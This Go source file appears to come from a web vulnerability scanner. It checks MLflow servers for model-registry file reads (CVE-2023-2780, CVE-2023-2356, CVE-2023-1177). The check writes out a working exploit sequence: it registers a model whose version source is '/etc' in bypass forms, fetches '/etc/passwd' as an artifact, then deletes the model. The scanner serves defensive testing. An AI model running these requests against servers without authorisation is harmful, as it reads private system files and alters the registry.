package apps

import (
	"bytes"
	"context"
	"encoding/json"
	"net/http"
	"net/url"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/internal/versions"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(MLflow{}) }

const (
	ruleMLflowLocalhost = "app.mlflow.cve-2023-2780"
	ruleMLflowSlashes   = "app.mlflow.cve-2023-2356"
)

// mlflowSources are the model version sources tried, each a directory of
// the server's own named as its model registry checks didn't catch.
var mlflowSources = []struct{ rule, source, how string }{
	// file://localhost/ passed the check for local paths CVE-2023-1177's
	// fix added (2.2.1) until 2.3.0.
	{ruleMLflowLocalhost, "file://localhost/etc/", "a file:// URI naming localhost"},
	// A path starting // passed until 2.3.1.
	{ruleMLflowSlashes, "//etc/", "a path starting with two slashes"},
}

// MLflow checks an MLflow tracking server's model registry for the
// artifact reads of CVE-2023-2780 (before 2.3.0; CVE-2023-1177 before
// 2.2.1, the flaw it bypasses) and CVE-2023-2356 (before 2.3.1): a model
// version whose source names a directory of the server's has that
// directory's files served as the version's artifacts, to anyone (MLflow
// has no authentication as it ships).
//
// On MLflow (its title), it registers a model with a name of its own, adds
// a version whose source is /etc in each form, asks for the version's
// artifact "passwd", and deletes the model: /etc/passwd's root line served
// is the finding. The release (/version) says whether CVE-2023-1177
// applies too. It creates and deletes a registered model, so it runs at
// --level intrusive.
type MLflow struct{}

func (MLflow) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.mlflow",
		Name: "MLflow model registry file read (CVE-2023-2780, CVE-2023-2356, CVE-2023-1177)",
		Description: "On MLflow, registers a model whose version's source names /etc (as file://localhost/etc/ and " +
			"//etc/), asks for its artifact passwd, and deletes the model: /etc/passwd served means anyone reads the " +
			"server's files.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Intrusive,
		Tags:          []string{"apps", "mlflow", "python", "path-traversal"},
		Rules:         []string{ruleMLflowLocalhost, ruleMLflowSlashes},
	}
}

func (MLflow) Run(ctx context.Context, env *engine.Env) error {
	home, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/"}).String())
	if err != nil || !strings.Contains(string(home.Body), "<title>MLflow") {
		return nil
	}
	version := ""
	if vex, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/version"}).String()); err == nil &&
		vex.Response.StatusCode == http.StatusOK && len(vex.Body) < 32 {
		version = strings.TrimSpace(string(vex.Body))
	}
	for _, s := range mlflowSources {
		if err := ctx.Err(); err != nil {
			return err
		}
		if f := mlflowRead(ctx, env, s.rule, s.source, s.how, version); f != nil {
			env.Emit(*f)
		}
	}
	return nil
}

// mlflowCall sends an MLflow REST call with a JSON body.
func mlflowCall(ctx context.Context, env *engine.Env, method, path string, body any) *httpx.Exchange {
	b, _ := json.Marshal(body)
	req, err := http.NewRequestWithContext(ctx, method, env.Target.ResolveReference(&url.URL{Path: path}).String(), bytes.NewReader(b))
	if err != nil {
		return nil
	}
	req.Header.Set("Content-Type", "application/json")
	ex, err := env.HTTP.Do(req)
	if err != nil {
		return nil
	}
	return ex
}

// mlflowRead registers a model whose version's source is source, reads
// its artifact passwd, and deletes the model.
func mlflowRead(ctx context.Context, env *engine.Env, rule, source, how, version string) *finding.Finding {
	name := "yawast-" + strings.ToLower(inject.Letters(10))
	created := mlflowCall(ctx, env, http.MethodPost, "/ajax-api/2.0/mlflow/registered-models/create", map[string]string{"name": name})
	if created == nil || created.Response.StatusCode != http.StatusOK {
		return nil
	}
	defer mlflowCall(context.WithoutCancel(ctx), env, http.MethodDelete, "/ajax-api/2.0/mlflow/registered-models/delete", map[string]string{"name": name})
	mv := mlflowCall(ctx, env, http.MethodPost, "/ajax-api/2.0/mlflow/model-versions/create", map[string]string{"name": name, "source": source})
	if mv == nil || mv.Response.StatusCode != http.StatusOK {
		return nil
	}
	get := env.Target.ResolveReference(&url.URL{Path: "/model-versions/get-artifact",
		RawQuery: url.Values{"path": {"passwd"}, "name": {name}, "version": {"1"}}.Encode()}).String()
	ex, err := env.HTTP.Get(ctx, get)
	if err != nil || ex.Response.StatusCode != http.StatusOK {
		return nil
	}
	m := passwdLine.Find(ex.Body)
	if m == nil {
		return nil
	}
	ev := ex.Evidence()
	ev.Payload = `{"source":"` + source + `"}`
	ev.Highlight = string(m)
	ev.Related = append(ev.Related, mv.Exchange("The model version, its source "+source))
	ev.Data = map[string]string{"source": source, "model": name + " (deleted after)",
		"shown": "a model version whose source is " + how + " (" + source + ") had /etc/passwd served as its artifact"}
	if version != "" {
		ev.Data["version"] = version
		fixed, _ := versions.ParseVersion("2.2.1")
		if v, ok := versions.ParseVersion(version); ok && rule == ruleMLflowLocalhost && versions.Compare(v, fixed) < 0 {
			ev.Data["also"] = "CVE-2023-1177: MLflow " + version + " is before 2.2.1, which first refused local paths as sources"
		}
	}
	return &finding.Finding{RuleID: rule, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: env.Target.ResolveReference(&url.URL{Path: "/ajax-api/2.0/mlflow/model-versions/create"}).String(),
			Method: http.MethodPost, Parameter: "source", ParameterIn: "body"}, Evidence: ev}
}
